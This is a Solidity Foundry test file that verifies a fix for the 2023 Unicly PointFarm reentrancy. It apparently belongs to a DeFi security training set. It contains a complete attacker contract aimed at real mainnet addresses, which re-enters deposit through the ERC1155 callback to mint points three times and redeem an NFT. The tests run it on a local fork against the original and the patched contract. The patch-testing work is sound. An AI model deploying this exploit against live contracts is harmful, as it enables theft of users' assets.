// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Unicly PointFarm (Sept 2023) ERC1155-mint reentrancy.
//
// The fix (patch/fix.diff): PointFarm.deposit() and withdraw() write user.rewardDebt
// BEFORE minting the pending points, instead of after (Checks-Effects-Interactions).
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/PointFarm.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the same
// code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2023-09-uniclyNFT_exp --match-path test/uniclyNFT_patch.sol -vv

interface IERC20Min {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface IUniPair {
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}

interface IPointFarmP {
    function balanceOf(address account, uint256 id) external view returns (uint256);
    function userInfo(uint256 pid, address user) external view returns (uint256 amount, uint256 rewardDebt);
    function pendingPoints(uint256 pid, address user) external view returns (uint256);
    function setApprovalForAll(address operator, bool approved) external;
    function deposit(uint256 pid, uint256 amount) external;
    function withdraw(uint256 pid, uint256 amount) external;
}

interface IPointShopP {
    function redeem(address uToken, uint256 internalID) external;
}

interface IERC721Min {
    function balanceOf(address owner) external view returns (uint256);
    function ownerOf(uint256 tokenId) external view returns (address);
}

IERC20Min constant WETH = IERC20Min(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IERC20Min constant UJENNY = IERC20Min(0xa499648fD0e80FD911972BbEb069e4c20e68bF22);
IUniPair constant UJENNY_WETH = IUniPair(0xEC5100AD159F660986E47AFa0CDa1081101b471d);
IPointFarmP constant POINT_FARM = IPointFarmP(0xd3C41c85bE295607E8EA5c58487eC5894300ee67);
IPointShopP constant POINT_SHOP = IPointShopP(0xcDCc535503CBA9286489b338b36156b4b75008f6);
IERC721Min constant REALM = IERC721Min(0x7AFe30cB3E53dba6801aa0EA647A0EcEA7cBe18d);

function calcAmountOut(uint256 reserveOut, uint256 reserveIn, uint256 amountIn) pure returns (uint256) {
    uint256 a = amountIn * 997;
    return (a * reserveOut) / (a + reserveIn * 1000);
}

/// The DeFiHackLabs attack from test/uniclyNFT_exp.sol, moved into its own contract so it
/// can run against both versions of PointFarm.
contract UniclyAttacker {
    uint256 public stake;
    uint256 public callbacks;

    /// Preparation: 0.5 WETH -> uJENNY, stake it in PointFarm pool 0.
    function prepare() external {
        UJENNY.approve(address(POINT_FARM), type(uint256).max);
        (uint112 rUJ, uint112 rW,) = UJENNY_WETH.getReserves();
        uint256 out = calcAmountOut(rUJ, rW, WETH.balanceOf(address(this)));
        WETH.transfer(address(UJENNY_WETH), WETH.balanceOf(address(this)));
        UJENNY_WETH.swap(out, 0, address(this), bytes(""));
        stake = UJENNY.balanceOf(address(this));
        POINT_FARM.deposit(0, stake);
    }

    /// Step 1 only: claim the pending points (the reentrant step).
    function claim() public {
        POINT_FARM.deposit(0, 0);
    }

    /// The full attack after the ~2-day wait.
    function attack() external {
        claim();
        POINT_FARM.withdraw(0, stake);
        (uint112 rUJ, uint112 rW,) = UJENNY_WETH.getReserves();
        uint256 out = calcAmountOut(rW, rUJ, stake);
        UJENNY.transfer(address(UJENNY_WETH), stake);
        UJENNY_WETH.swap(0, out, address(this), bytes(""));
        POINT_FARM.setApprovalForAll(address(POINT_SHOP), true);
        POINT_SHOP.redeem(address(UJENNY), 0);
    }

    function onERC1155Received(address, address, uint256, uint256, bytes calldata) external returns (bytes4) {
        ++callbacks;
        if (POINT_FARM.balanceOf(address(this), 0) <= 10_000) {
            POINT_FARM.deposit(0, 0);
        }
        return this.onERC1155Received.selector;
    }

    function onERC721Received(address, address, uint256, bytes calldata) external pure returns (bytes4) {
        return this.onERC721Received.selector;
    }
}

contract UniclyNFTPatchTest is Test {
    uint256 constant REALM_ID = 4689;
    uint256 constant FORK_BLOCK = 18_133_171;
    uint256 constant ATTACK_BLOCK = 18_149_401;
    string constant PATCHED_RUNTIME = "patch/runtime/0xd3c41c85be295607e8ea5c58487ec5894300ee67.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", FORK_BLOCK);
        vm.label(address(POINT_FARM), "PointFarm");
        vm.label(address(POINT_SHOP), "PointShop");
        vm.label(address(REALM), "Realm");
    }

    function _applyPatch() internal {
        vm.etch(address(POINT_FARM), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _prepared() internal returns (UniclyAttacker attacker, uint256 earned) {
        attacker = new UniclyAttacker();
        deal(address(WETH), address(attacker), 500e15);
        attacker.prepare();
        vm.roll(ATTACK_BLOCK); // ~2 days of point accrual, as in the PoC
        earned = POINT_FARM.pendingPoints(0, address(attacker));
    }

    /// Control: on the original PointFarm the reentrancy mints the same pending 3x and
    /// the attacker redeems Realm #4689.
    function test_vulnerable_reentrancyStealsRealm() public {
        (UniclyAttacker attacker, uint256 earned) = _prepared();
        assertEq(REALM.ownerOf(REALM_ID), address(POINT_SHOP));
        attacker.attack();
        emit log_named_uint("vulnerable: points legitimately earned", earned);
        emit log_named_uint("vulnerable: points left after paying 10,000", POINT_FARM.balanceOf(address(attacker), 0));
        assertEq(REALM.ownerOf(REALM_ID), address(attacker), "attacker redeemed the Realm");
        assertEq(POINT_FARM.balanceOf(address(attacker), 0), 3 * earned - 10_000, "minted the same pending 3x");
    }

    /// Same attack on the patched PointFarm: the re-entrant deposits mint nothing, the
    /// attacker holds only the points it earned, and redeem reverts. PointShop keeps the NFT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        (UniclyAttacker attacker, uint256 earned) = _prepared();
        emit log_named_uint("patched: points legitimately earned", earned);

        vm.expectRevert(bytes("ERC1155: burn amount exceeds balance"));
        attacker.attack();

        assertEq(REALM.ownerOf(REALM_ID), address(POINT_SHOP), "Realm stays in PointShop");
        assertEq(REALM.balanceOf(address(attacker)), 0, "attacker holds no Realm");

        // The reentrant claim on its own: re-entry still happens, but only `earned` is minted.
        attacker.claim();
        uint256 points = POINT_FARM.balanceOf(address(attacker), 0);
        emit log_named_uint("patched: points after the reentrant claim", points);
        emit log_named_uint("patched: onERC1155Received calls", attacker.callbacks());
        assertEq(points, earned, "points minted exactly once");
        assertLt(points, 10_000, "not enough points to redeem");
        assertEq(attacker.callbacks(), 1, "the nested deposit mints nothing, so no second callback");
    }

    /// The patch keeps farming working: an honest staker gets exactly its pending points,
    /// a repeated claim in the same block gets nothing, and withdraw returns the stake.
    function test_patched_honestStakerClaimsOnce() public {
        _applyPatch();
        address alice = makeAddr("alice");
        // Small stake: PointFarm's accPointsPerShare is a whole number of points per 1e18 uJENNY
        // (pointsPerBlock is tiny), so a large stake would round the 2-day accrual down to 0.
        deal(address(WETH), alice, 0.25 ether);

        vm.startPrank(alice);
        (uint112 rUJ, uint112 rW,) = UJENNY_WETH.getReserves();
        uint256 out = calcAmountOut(rUJ, rW, 0.25 ether);
        WETH.transfer(address(UJENNY_WETH), 0.25 ether);
        UJENNY_WETH.swap(out, 0, alice, bytes(""));
        UJENNY.approve(address(POINT_FARM), type(uint256).max);
        POINT_FARM.deposit(0, out);
        vm.stopPrank();

        vm.roll(ATTACK_BLOCK);
        uint256 pending = POINT_FARM.pendingPoints(0, alice);
        assertGt(pending, 0, "points accrued");

        vm.startPrank(alice);
        POINT_FARM.deposit(0, 0);
        assertEq(POINT_FARM.balanceOf(alice, 0), pending, "claimed exactly the pending points");
        assertEq(POINT_FARM.pendingPoints(0, alice), 0, "nothing left to claim");
        POINT_FARM.deposit(0, 0);
        assertEq(POINT_FARM.balanceOf(alice, 0), pending, "a second claim mints nothing");

        uint256 before = UJENNY.balanceOf(alice);
        POINT_FARM.withdraw(0, out);
        vm.stopPrank();
        assertEq(UJENNY.balanceOf(alice) - before, out, "stake returned");
        (uint256 amount,) = POINT_FARM.userInfo(0, alice);
        assertEq(amount, 0);
        emit log_named_uint("patched: alice points", POINT_FARM.balanceOf(alice, 0));
    }
}
